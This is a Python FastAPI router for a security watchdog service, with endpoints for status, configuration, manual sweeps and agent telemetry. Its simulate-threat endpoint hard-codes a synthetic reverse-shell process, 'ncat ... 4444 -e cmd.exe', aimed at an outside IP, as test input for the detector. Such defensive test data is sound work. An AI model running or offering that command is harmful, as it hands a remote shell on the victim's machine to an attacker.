"""Continuous background watchdog API endpoints (status, manual sweep, toggle, agent heartbeat)."""

from __future__ import annotations

from typing import Any

from fastapi import APIRouter, Depends
from pydantic import BaseModel, Field
from sqlalchemy.orm import Session

from backend.auth.authorization import get_current_user
from backend.database.database import get_db
from backend.database.models import User
from backend.services.watchdog_service import watchdog_engine

router = APIRouter(prefix="/api/watchdog", tags=["Auto Watchdog"])


class WatchdogConfigRequest(BaseModel):
    enabled: bool = True
    interval_seconds: int = Field(default=15, ge=5, le=300)


class WatchdogHeartbeatRequest(BaseModel):
    hostname: str = Field(default="laptop-agent", max_length=120)
    processes: list[dict[str, Any]] = Field(default_factory=list, max_length=300)
    connections: list[dict[str, Any]] = Field(default_factory=list, max_length=300)
    files: list[dict[str, Any]] = Field(default_factory=list, max_length=50)


@router.get("/status")
def get_watchdog_status(_: User = Depends(get_current_user)):
    return watchdog_engine.status_payload()


@router.post("/config")
def update_watchdog_config(
    payload: WatchdogConfigRequest,
    _: User = Depends(get_current_user),
):
    watchdog_engine.enabled = payload.enabled
    watchdog_engine.interval_seconds = payload.interval_seconds
    return watchdog_engine.status_payload()


@router.post("/scan-now")
async def trigger_watchdog_scan(
    current_user: User = Depends(get_current_user),
    db: Session = Depends(get_db),
):
    result = await watchdog_engine.run_host_sweep(
        db=db,
        organization_id=current_user.organization_id,
        user_id=current_user.id,
    )
    return {**watchdog_engine.status_payload(), "sweep_result": result}


@router.post("/heartbeat")
def receive_agent_heartbeat(
    payload: WatchdogHeartbeatRequest,
    current_user: User = Depends(get_current_user),
    db: Session = Depends(get_db),
):
    """Ingest live telemetry from a standalone laptop watchdog agent (scripts/laptop_agent.py)."""
    res = watchdog_engine.evaluate_telemetry(
        db,
        processes=payload.processes,
        connections=payload.connections,
        files=payload.files,
        hostname=payload.hostname,
        organization_id=current_user.organization_id,
        user_id=current_user.id,
    )
    return {**watchdog_engine.status_payload(), "sweep_result": res}


@router.post("/simulate-threat")
def simulate_watchdog_threat(
    current_user: User = Depends(get_current_user),
    db: Session = Depends(get_db),
):
    """Trigger a safe synthetic suspicious process + C2 IP finding to verify instant warnings."""
    res = watchdog_engine.evaluate_telemetry(
        db,
        processes=[
            {"name": "ncat.exe", "pid": "9942", "cmdline": "ncat 185.220.101.45 4444 -e cmd.exe"},
        ],
        connections=[
            {"local_ip": "127.0.0.1", "local_port": 54120, "remote_ip": "185.220.101.45", "remote_port": 4444},
        ],
        files=[],
        hostname=watchdog_engine.hostname,
        organization_id=current_user.organization_id,
        user_id=current_user.id,
        force_warn=True,
    )
    return {**watchdog_engine.status_payload(), "sweep_result": res}
